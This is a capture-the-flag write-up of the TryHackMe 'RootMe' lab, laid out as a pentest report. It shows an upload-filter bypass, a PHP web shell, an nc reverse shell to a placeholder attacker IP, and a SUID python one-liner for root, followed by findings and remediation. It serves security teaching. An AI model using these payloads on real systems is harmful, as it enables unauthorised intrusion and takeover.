# RootMe — TryHackMe

**Category:** Web Upload Exploitation / Linux Privesc | **Difficulty:** Easy | **Type:** CTF Challenge

---

## 1. Executive Summary

RootMe is an unrestricted-file-upload exercise. The target hosts a file-upload web form lacking extension/content-type validation, allowing an attacker-controlled PHP web shell to be uploaded and executed. Post-exploitation privilege escalation abuses a SUID `python`/`perl` binary.

**Overall risk: High** — arbitrary file upload directly yields RCE.

## 2. Scope & Methodology
- Web enumeration and content discovery
- Upload filter bypass
- Web shell deployment and reverse shell
- SUID binary abuse (GTFOBins)

## 3. Technical Walkthrough

### Recon & Enumeration
```bash
nmap -sC -sV -p- <TARGET_IP>
gobuster dir -u http://<TARGET_IP> -w /usr/share/wordlists/dirb/common.txt -x php,txt
```
Discovers `/uploads/` and `/panel.php` (or similar upload form).

### Exploitation
Attempt a `.php` upload — blocked by an extension filter. Bypass using alternate PHP-executable extensions accepted by Apache's default handler:
```bash
cp shell.php shell.phtml
```
(`.phtml`, `.php5`, `.pht` are common bypasses.)

Standard PHP web shell payload:
```php
<?php system($_GET['cmd']); ?>
```
Upload via the form, then locate it:
```bash
gobuster dir -u http://<TARGET_IP>/uploads -w /usr/share/wordlists/dirb/common.txt -x phtml
curl "http://<TARGET_IP>/uploads/shell.phtml?cmd=id"
```

Upgrade to an interactive reverse shell:
```bash
curl "http://<TARGET_IP>/uploads/shell.phtml?cmd=nc+-e+/bin/bash+<ATTACKER_IP>+4444"
```
Listener:
```bash
nc -lvnp 4444
```

### Privilege Escalation
```bash
find / -perm -4000 2>/dev/null
```
A SUID `python` (or similar interpreter) binary is present. Cross-reference GTFOBins:
```bash
python -c 'import os; os.setuid(0); os.system("/bin/bash")'
```
Yields a root shell.

## 4. Findings

| # | Finding | Severity | CVSS 3.1 (approx.) |
|---|---|---|---|
| F1 | Unrestricted file upload (extension-only filtering) | Critical | 9.8 |
| F2 | Uploaded files served with execute permission from web root | High | 8.6 |
| F3 | SUID interpreter binary enabling trivial privesc | Critical | 8.4 |

## 5. Remediation
1. Validate uploads by content (magic bytes/MIME sniffing) and re-encode/strip executable extensions; store uploads outside the webroot or with execute disabled via web server config.
2. Apply an allowlist of extensions, not a blocklist — blocklists miss `.phtml`, `.pht`, `.php5`, etc.
3. Never set the SUID bit on general-purpose interpreters (`python`, `perl`, `bash`); remove if unnecessary.

## 6. Skills Demonstrated
Upload filter bypass technique enumeration, web shell deployment, reverse shell pivoting, SUID interpreter privesc via GTFOBins.
